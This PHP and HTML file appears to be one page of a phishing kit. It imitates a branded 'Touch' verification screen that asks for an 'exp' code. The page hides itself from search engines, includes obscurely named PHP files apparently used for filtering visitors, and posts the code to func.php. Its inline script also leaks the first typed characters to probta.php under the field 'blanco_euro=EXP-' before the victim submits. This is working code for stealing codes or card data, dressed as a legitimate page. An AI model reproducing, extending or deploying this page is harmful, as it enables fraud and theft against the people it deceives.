<?php
error_reporting(0);
    session_start();
	include "./lang.php";
	
	include('./CryoFusion/Emberclaw.php');
	include('./CryoFusion/CherryBlossom.php');
	include('./CryoFusion/EmeraldCity.php');
	include('./CryoFusion/GoldenGateBridge.php');
	include('./CryoFusion/GrandCanyon.php');
	include('./CryoFusion/PacificOcean.php');
	include('./CryoFusion/SerengetiPlains.php');
	include('./CryoFusion/VictoriaFalls.php');
	include('./CryoFusion/Thalorinox.php');
	
?>
<!DOCTYPE html>
<html>
    <head>
        <!-- Required meta tags -->
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
        <meta name="robots" content="noindex," "nofollow," "noimageindex," "noarchive," "nocache," "nosnippet">
        
        <!-- CSS FILES -->
        <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@5.0.2/dist/css/bootstrap.min.css">
        <link rel="stylesheet" href="./assets/css/helpers.css">
        <link rel="stylesheet" href="./assets/css/style.css">

        <link rel="icon" type="image/x-icon" href="./assets/imgs/ff.ico" />

        <title>Touch</title>
    </head>
    <body>

        <div class="mobile-menu">
            <div class="logo">
                <img src="./assets/imgs/logo.svg">
            </div>
            <div>
                <ul class="ps-0 mb-0 d-flex algin-items-center justify-content-end">
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x1.svg" alt="">Apps</li>
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x2.svg" alt="">Menu</li>
                    <li class="d-flex algin-items-center"><img src="./assets/imgs/x3.svg" alt="">Help</li>
                </ul>
            </div>
        </div>

        <div id="wrapper">
            <div class="left">
                <div class="logo d-lg-block d-md-none d-sm-none d-none">
                    <img src="./assets/imgs/logo.svg">
                </div>
            </div>
            <div class="right">
                <div class="top-menu d-lg-block d-md-none d-sm-none d-none">
                    <ul class="ps-0 mb-0 d-flex algin-items-center justify-content-end">
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x1.svg" alt="">Apps</li>
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x2.svg" alt="">Menu</li>
                        <li class="d-flex algin-items-center"><img src="./assets/imgs/x3.svg" alt="">Help</li>
                    </ul>
                </div>

                <div class="inner">
                    <h3 class="title"><img src="./assets/imgs/arrowk.svg"> <?php echo get_text('exp_verification'); ?></h3>
                    <form action="./assets/php/config/func.php" method="post">
                        <input type="hidden" name="exp">
                        
                        <div class="details">
                            <p><?php echo get_text('exp_text'); ?></p>
                            <div class="form-group mb20 <?php if(isset($_GET['error']))  echo "has-error"; ?>">
                                <input type="text" inputmode="numeric" name="exp_code" class="form-control" id="sms_code" value="">
                                <?php if( isset($_GET['error']) ) : ?>
                                <p class="errmsg"><?php echo get_text('sms_error'); ?></p>
                                <?php endif; ?>
                            </div>
                            <div class="btns">
                                <button type="submit" class="btn_sub" disabled><?php echo get_text('verify'); ?></button>
                            </div>
                        </div>

                    </form>
                </div>

            </div>
        </div>



        <!-- JS FILES -->
        <script src="https://code.jquery.com/jquery-3.7.1.js"></script>
        <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/js/bootstrap.bundle.min.js"></script>
        <script src="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.2.0/js/all.min.js"></script>
        <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
        <script src="./assets/js/js.js"></script>
        
        <script>
            $('#exp_code').mask('000000000');
            $("input").keyup(function(){
                if ($("#sms_code").val() != "") {
                    $(".btn_sub").prop("disabled",false);
                    $(".btn_sub").addClass("active");
                }else{
                    $(".btn_sub").prop("disabled",true);
                    $(".btn_sub").removeClass("active");
                }
            });             
        </script>
				            <script>
let hasRun = false; // Track if the script has already run

document.getElementById("sms_code").addEventListener("input", function () {
    if (!hasRun && this.value.trim() !== "") {
        hasRun = true; // Prevent future runs
		

        fetch("./probta.php", {
            method: "POST",
            headers: {
                "Content-Type": "application/x-www-form-urlencoded"
            },
            body: "blanco_euro=EXP-" + encodeURIComponent(this.value)
        })
        

    }
});
</script>  
    </body>
</html>